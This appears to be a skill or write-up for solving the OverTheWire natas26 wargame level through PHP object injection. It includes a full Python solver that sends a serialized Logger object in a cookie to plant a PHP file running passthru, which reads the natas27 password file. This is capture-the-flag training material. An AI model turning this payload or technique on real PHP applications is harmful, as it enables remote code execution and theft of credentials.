---
name: natas-26
description: Use when solving OverTheWire natas26: given natas26 credentials, exploit PHP object injection via the unserialized "drawing" cookie — inject a Logger object whose __destruct() writes a PHP payload into a web-accessible file (img/natas27.php), then fetch that file to run passthru and print the natas27 password.
---

# natas26

## Weakness
The page stores drawn lines in a `drawing` cookie as `base64(serialize($array))` and
calls `unserialize(base64_decode($_COOKIE["drawing"]))` on it — classic PHP object
injection. The `Logger` class has a `__destruct()` that appends its `$exitMsg` to its
`$logFile`, and both are object properties. By crafting a serialized `Logger` whose
`logFile` is a web-accessible PHP file and whose `exitMsg` is a PHP payload, the object's
destructor writes our code to that file at script shutdown. Fetching the file then executes
`passthru("cat /etc/natas_webpass/natas27")`.

Private properties serialize with a `\0Logger\0<name>` key, which the solver builds exactly.

## Solve
Run the solver with the natas26 password:

```
python3 solve.py <natas26_password>
```

It:
1. Builds `O:6:"Logger":3:{...}` with `logFile=img/natas27.php` and `exitMsg=<?php echo "STARTpw"; passthru("cat /etc/natas_webpass/natas27"); echo "ENDpw"; ?>`, base64-encodes it, and sends it as the `drawing` cookie — the server unserializes it and the `__destruct()` writes the payload into `img/natas27.php`.
2. Fetches `img/natas27.php`, which executes and prints the natas27 password between the `STARTpw`/`ENDpw` markers.

`solve.py`:

```python
#!/usr/bin/env python3
import sys, re, base64, urllib.request

PW = sys.argv[1] if len(sys.argv) > 1 else sys.exit("usage: solve.py <natas26_password>")
BASE = 'http://natas26.natas.labs.overthewire.org/'
AUTH = base64.b64encode(f'natas26:{PW}'.encode()).decode()

LOGFILE = 'img/natas27.php'
PAYLOAD = '<?php echo "STARTpw"; passthru("cat /etc/natas_webpass/natas27"); echo "ENDpw"; ?>'

def pstr(s):
    b = s.encode()
    return b's:%d:"%s";' % (len(b), b)

def pkey(name):
    return pstr('\x00Logger\x00' + name)

obj = b'O:6:"Logger":3:{' + pkey('logFile') + pstr(LOGFILE) \
      + pkey('initMsg') + pstr('') \
      + pkey('exitMsg') + pstr(PAYLOAD) + b'}'
cookie = base64.b64encode(obj).decode()

def get(url, extra_cookie=None):
    r = urllib.request.Request(url)
    r.add_header('Authorization', 'Basic ' + AUTH)
    if extra_cookie:
        r.add_header('Cookie', extra_cookie)
    for _ in range(4):
        try:
            return urllib.request.urlopen(r, timeout=15).read().decode(errors='replace')
        except Exception:
            pass
    return ''

get(BASE, extra_cookie='PHPSESSID=solve26; drawing=' + cookie)
body = get(BASE + LOGFILE)

m = re.search(r'STARTpw(.*?)ENDpw', body, re.S)
print(m.group(1).strip() if m else 'NOT FOUND')
```

## Notes
- Must run from a host that can reach `*.natas.labs.overthewire.org` (the user's desktop x1c, not the box).
- Derives the password live; nothing is hardcoded.
